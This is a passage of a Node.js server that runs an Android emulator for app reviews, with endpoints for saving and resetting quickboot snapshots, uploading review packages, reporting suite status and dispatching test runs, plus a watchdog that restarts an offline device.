      // shipping a golden snapshot that always stalls.
      res.statusCode = 409;
      res.end(JSON.stringify({
        ok: false,
        error: "This emulator was started with snapshots disabled, so it cannot save a loadable quickboot snapshot. Start the runner with ANDROID_PREWARM=true.",
        snapshot: SNAPSHOT_NAME,
        health: deviceHealth(),
      }));
      return;
    }
    const mode = normalizeDeviceMode(body.mode || state.mode || DEFAULT_DEVICE_MODE);
    const snapshot = String(body.snapshot || SNAPSHOT_NAME).trim() || SNAPSHOT_NAME;
    const started = Date.now();
    try {
      await ensureEmulator({ mode });
      if (body.clean !== false) {
        const packages = await adb(["shell", "pm", "list", "packages", "-3"], { timeoutMs: 30000, maxOutput: 20000 }).catch(() => null);
        const names = String(packages?.stdout || "")
          .split(/\r?\n/)
          .map((line) => line.replace(/^package:/, "").trim())
          .filter(Boolean);
        for (const name of names) {
          await adb(["shell", "pm", "uninstall", name], { timeoutMs: 30000 }).catch(() => null);
        }
      }
      await adb(["shell", "settings", "put", "global", "window_animation_scale", "0"], { timeoutMs: 15000 }).catch(() => null);
      await adb(["shell", "settings", "put", "global", "transition_animation_scale", "0"], { timeoutMs: 15000 }).catch(() => null);
      await adb(["shell", "settings", "put", "global", "animator_duration_scale", "0"], { timeoutMs: 15000 }).catch(() => null);
      await adb(["shell", "settings", "put", "global", "stay_on_while_plugged_in", "3"], { timeoutMs: 15000 }).catch(() => null);
      await adb(["shell", "svc", "power", "stayon", "true"], { timeoutMs: 15000 }).catch(() => null);
      await adb(["logcat", "-c"], { timeoutMs: 15000 }).catch(() => null);
      const avd = state.avd;
      // Save explicitly. Relying on the emulator's shutdown path leaves a
      // partial ram.bin on this host, because `adb emu kill` may exit before
      // the 2 GB guest image has been flushed.
      const saved = await adb(["emu", "avd", "snapshot", "save", snapshot], { timeoutMs: 600000 });
      if (saved.code !== 0 || /KO:|error|failed/i.test(`${saved.stdout || ""} ${saved.stderr || ""}`)) {
        throw new Error(String(saved.stderr || saved.stdout || "Snapshot save failed.").slice(0, 300));
      }
      await stopEmulatorForSnapshot();
      // Restarting loads the snapshot we just wrote, which also proves it is
      // loadable instead of reporting a disk-only snapshot as success.
      await ensureEmulator({ mode, restoreSnapshot: true });
      const ok = Boolean(state.ready) && !state.snapshotLoadFailed && Boolean(avd && emulatorSnapshotExists(avd, snapshot));
      res.statusCode = ok ? 200 : 500;
      res.end(JSON.stringify({
        ok,
        snapshot,
        mode,
        avd,
        duration_ms: Date.now() - started,
        output: state.snapshotLoadFailed
          ? "Snapshot was written but could not be loaded; it is not a usable quickboot snapshot."
          : "Snapshot saved by a clean emulator exit and reloaded.",
        health: deviceHealth(),
      }));
    } catch (error) {
      res.statusCode = 500;
      res.end(JSON.stringify({ ok: false, error: publicError(error), snapshot, duration_ms: Date.now() - started, health: deviceHealth() }));
    }
    return;
  }
  if (url.pathname === "/reset" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const started = Date.now();
    try {
      const packageName = String(body.package_name || "").trim();
      if (packageName) {
        await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
        await adb(["shell", "pm", "uninstall", packageName], { timeoutMs: 60000 }).catch(() => null);
      }
      await adb(["logcat", "-c"], { timeoutMs: 15000 }).catch(() => null);
      const snapshot = String(body.snapshot || SNAPSHOT_NAME).trim() || SNAPSHOT_NAME;
      if (body.restart !== false) {
        await stopEmulator("reset to golden snapshot");
        await ensureEmulator({ mode: normalizeDeviceMode(body.mode || state.mode || DEFAULT_DEVICE_MODE) });
      }
      res.statusCode = 200;
      res.end(JSON.stringify({
        ok: true,
        snapshot,
        package_name: packageName || null,
        duration_ms: Date.now() - started,
        health: deviceHealth(),
      }));
    } catch (error) {
      res.statusCode = 500;
      res.end(JSON.stringify({ ok: false, error: publicError(error), duration_ms: Date.now() - started, health: deviceHealth() }));
    }
    return;
  }
  if (url.pathname === "/suite/cancel" && req.method === "POST") {
    let body;
    try {
      body = await readBody(req);
    } catch (error) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: publicError(error) }));
      return;
    }
    cancelSuite(String(body.review_id || ""));
    res.statusCode = 200;
    res.end(JSON.stringify({ ok: true }));
    return;
  }
  if (url.pathname.startsWith("/package/") && req.method === "POST") {
    const reviewId = decodeURIComponent(url.pathname.slice("/package/".length));
    if (!/^[A-Za-z0-9-]{8,64}$/.test(reviewId)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "Invalid review id." }));
      return;
    }
    const dir = path.join(DATA_DIR, "reviews", reviewId);
    fs.mkdirSync(dir, { recursive: true });
    const target = path.join(dir, "upload.zip");
    const temp = `${target}.uploading`;
    const out = fs.createWriteStream(temp);
    let size = 0;
    let failed = false;
    const fail = (message) => {
      if (failed) return;
      failed = true;
      try { out.destroy(); } catch { /* ignore */ }
      try { fs.rmSync(temp, { force: true }); } catch { /* ignore */ }
      res.statusCode = 400;
      res.end(JSON.stringify({ error: message }));
    };
    req.on("data", (chunk) => {
      if (failed) return;
      size += chunk.length;
      if (size > MAX_PACKAGE_BYTES) {
        fail("Package exceeds the upload limit.");
        req.destroy();
        return;
      }
      if (!out.write(chunk)) req.pause();
    });
    out.on("drain", () => { if (!failed) req.resume(); });
    req.on("end", () => {
      if (failed) return;
      out.end(() => {
        try {
          fs.renameSync(temp, target);
          res.statusCode = 200;
          res.end(JSON.stringify({ ok: true, bytes: size }));
        } catch (error) {
          fail(`Could not store the package: ${error?.message || error}`);
        }
      });
    });
    req.on("error", () => fail("Package upload failed."));
    return;
  }
  if (url.pathname === "/suite/status" && req.method === "GET") {
    const reviewId = String(url.searchParams.get("review_id") || "");
    const progress = state.suiteProgress;
    if (!progress || progress.reviewId !== reviewId) {
      res.statusCode = 200;
      res.end(JSON.stringify({ status: "idle" }));
      return;
    }
    res.statusCode = 200;
    res.end(JSON.stringify(progress));
    return;
  }
  if (!["/run", "/suite", "/helper-apk", "/helper-apk/run"].includes(url.pathname) || req.method !== "POST") {
    res.statusCode = 404;
    res.end(JSON.stringify({ error: "Not found." }));
    return;
  }
  let body;
  try {
    body = await readBody(req);
  } catch (error) {
    res.statusCode = 400;
    res.end(JSON.stringify({ error: publicError(error) }));
    return;
  }
  let result;
  try {
    const handler = url.pathname === "/suite"
      ? handleSuite
      : url.pathname === "/helper-apk"
        ? handleHelperBuild
        : url.pathname === "/helper-apk/run"
          ? handleHelperRun
          : handleRun;
    result = await enqueueDeviceOperation(() => handler(body));
  } catch (error) {
    res.statusCode = 500;
    res.end(JSON.stringify({ error: publicError(error) }));
    return;
  }
  res.statusCode = result.status;
  res.end(JSON.stringify(result.body));
});

process.on("SIGTERM", () => {
  state.stopping = true;
  stopEmulatorAdbProxy();
  try { state.emulator?.kill("SIGKILL"); } catch { /* ignore */ }
  process.exit(0);
});

server.listen(PORT, "0.0.0.0", () => {
  log(`android-runner listening on :${PORT}; API ${API_LEVEL}; default device mode ${DEFAULT_DEVICE_MODE}; playstore AVD ${PLAYSTORE_AVD}`);
});

// An emulator can keep its console/ADB ports open while the guest goes
// offline. That looks healthy to a port check but burns CPU and blocks every
// probe. Stop it after a minute of offline responses so the caller can restart.
let offlineChecks = 0;
setInterval(async () => {
  if (state.deviceReviewId && !state.ready && !state.booting && state.startRequestedAt
    && Date.now() - state.startRequestedAt > 60000) {
    log("watchdog: device start is wedged; resetting emulator boot state");
    state.startRequestedAt = 0;
    try { state.bootAbort?.abort(); } catch { /* ignore */ }
    state.bootAbort = null;
    state.booting = null;
    // Drop any wedged serialized boot waiter so the next request can run.
    emulatorBootQueue = Promise.resolve();
    await stopEmulator("stuck device start watchdog").catch(() => null);
    return;
  }
  if (!state.ready || state.booting || !state.serial) {
    offlineChecks = 0;
    return;
  }
  const result = await adb(["get-state"], { timeoutMs: 4000 }).catch(() => null);
  const online = result?.code === 0 && /^device$/m.test(String(result.stdout || "").trim());
  if (online) {
    offlineChecks = 0;
    return;
  }
  offlineChecks += 1;
  if (offlineChecks >= 4) {
    offlineChecks = 0;
    log("watchdog: device is offline; stopping the emulator for recovery");
    await stopEmulator("adb offline watchdog").catch(() => null);
  }
}, 15000).unref?.();
